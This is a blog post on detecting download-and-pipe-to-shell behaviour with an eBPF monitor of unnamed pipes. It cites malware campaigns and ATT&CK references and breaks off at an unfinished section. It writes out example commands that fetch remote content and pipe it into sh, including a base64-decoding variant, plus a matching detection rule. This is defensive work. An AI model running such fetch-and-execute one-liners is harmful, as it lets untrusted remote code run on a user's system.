---
layout: post
title: Monitoring Unnamed Pipes with eBPF
permalink: /posts/ebpf-pipemon
tags: [ebpf linux]
---

[https://github.com/ch0mler/ebpf-pipemon](https://github.com/ch0mler/ebpf-pipemon)

There's a particular detection I always wanted to write at Red Canary while working on the
Cloud Workload Protection project: downloading a file and piping directly into a shell.

This is a [well-known bad practice](https://kodekloud.com/blog/is-it-safe-to-pipe-curl-into-bash/), but it's [incredibly common](https://kubikpixel.github.io/pipeinstall/), especially in Linux malware.

```sh
$ curl example.local | sh
# alternate between curl and wget using shell redirects
$ (curl example.local || wget example.local) | sh
# including base64 decoding
$ curl example.local | base64 -d | sh
```

While this is an easy command to run and interpret as a user, connecting the two sides of the pipe
is actually surprisingly complex. I've already covered how those redirections work in [The Linux Terminal](/linux-overview/terminal),
and we know the [filesystem doesn't have a persistent pipe concept](/linux-overview/linux-filesystem),
so we have to monitor some syscalls and collect some process metadata to stitch everything together.

## Pipes In The Wild

There are a lot of cases where this type of detection is highly relevant, but we don't really realize it.

Many scripting interpreters use unnamed pipes to communicate with their subprocesses:

* Python uses [pipes](https://docs.python.org/3/library/subprocess.html#subprocess.PIPE) in both `Popen` and `subprocess.run`
* Ruby uses [pipes](https://www.rubydoc.info/stdlib/core/IO.pipe) to communicate in `IO.popen` calls
* PHP's [proc_open](https://www.php.net/manual/en/function.proc-open.php) and [popen](https://www.php.net/manual/en/function.popen.php) calls both leverage unnamed pipes

Anytime malware uses shell redirects or direct piping to a shell, we know an unnamed pipe is being used and have an avenue for detection:

* [Mini Shai-Hulud](https://www.trendmicro.com/en_us/research/26/e/analyzing-teampcp-supply-chain-attacks.html) calls Python's `subprocess.run` function
* Palo Alto's Unit42 [has also documented](https://unit42.paloaltonetworks.com/cve-2024-3400/) an exploit campaign where `wget` output is piped to `bash`
* Red Canary [wrote about this technique years ago](https://www.zscaler.com/blogs/cybersecurity-best-practices/rocke-cryptominer) when analyzing the Rocke cryptojacking malware,
    and trawling through several malicious shell scripts found on Pastebin:
    [first]((https://www.zscaler.com/blogs/cybersecurity-best-practices/a-pastebin-scraper-steganography-and-a-persistent-linux-backdoor)),
    [second](https://www.zscaler.com/blogs/cybersecurity-best-practices/frankenstein-was-a-hack-the-copy-paste-cryptominer)
* At a lower level, [Trend Micro has documented](https://www.trendmicro.com/en_us/research/22/c/cyclops-blink-sets-sights-on-asus-routers--.html) some malware called Cyclops Blink explicitly calling the `pipe()` glibc function when targeting Asus routers

## eBPF Pipemon

In order to write the pipe monitor, we first need to identify how we want to build our final detection. Something like:

```py
(src.startswith("curl") || src.startswith("wget")) &&
dst.endswith("sh")
```

This means we need to identify the name of both the `src` process (the pipe writer) and the `dst` process (the pipe reader).

### Pipe Reader/Writer

For every process, the PID should be tracked so we can gather additional metadata in userspace,
and the name can be extracted from [/proc/$PID/comm](https://www.man7.org/linux/man-pages/man5/proc_pid_comm.5.html)
or [/proc/$PID/exe](https://www.man7.org/linux/man-pages/man5/proc_pid_exe.5.html).
The direction, on the other hand, needs to be interpreted from the standard file descriptors (STDIN or STDOUT).

We also can't just look at every process's file descriptors and look for a pipe reference,
as that would be too much load on the system; we need to first look for a pipe being created and then monitor who uses it later.
Pipes get created with either the `pipe()` or `pipe2()` syscalls - they are very similar except the latter allows
for some additional control via parameter flags. We don't really care about the type of pipe right now, so we can treat them equally.

### Pipe Creator

The `pipe()` family of syscalls ([man page here](https://www.man7.org/linux/man-pages/man2/pipe.2.html)) returns both ends of the pipe
as two file descriptors. We know the reader process and the writer process each only have access to one end of the pipe, so we know
neither of those processes can be the pipe originator. That really only leaves one process as our pipe creator: the parent process.

The parent process (in our case likely a shell) creates the pipe with one of these syscalls, then passes either the read end
or write end to the correct child process as a file descriptor. By monitoring this pipe creation process, we can keep state
until we see the parent fork a new process and pass the file descriptor to it.

### Pipe Direction

Since the parent process is going to be the originator of both our pipe ends, we also need some way of differentiating the two.
The reader end will have its STDIN (`/proc/$PID/fd/0`) replaced with our pipe file descriptor; the writer end will have its
STDOUT (`/proc/$PID/fd/1`) replaced with the other pipe file descriptor.

<!-- <TO BE CONTINUED> -->

Now we know we need:

* The process PID
* The process name via `/proc/$PID/comm` or `/proc/$PID$/exe`
* The process creating the pipe via `pipe()` and `pipe2()` syscalls
* Each process's standard input and standard output

## MITRE ATT&CK References

* [ATT&CK Technique T1559: Inter-Process Communication](https://attack.mitre.org/techniques/T1559/)
* [Detect Abuse of Inter-Process Communication (T1559)](https://attack.mitre.org/detectionstrategies/DET0493/)
* [ATT&CK Data Components: Named Pipe Metadata](https://attack.mitre.org/datacomponents/DC0048/)
    * Notice there is no "unnamed pipe" data component - a blind spot!
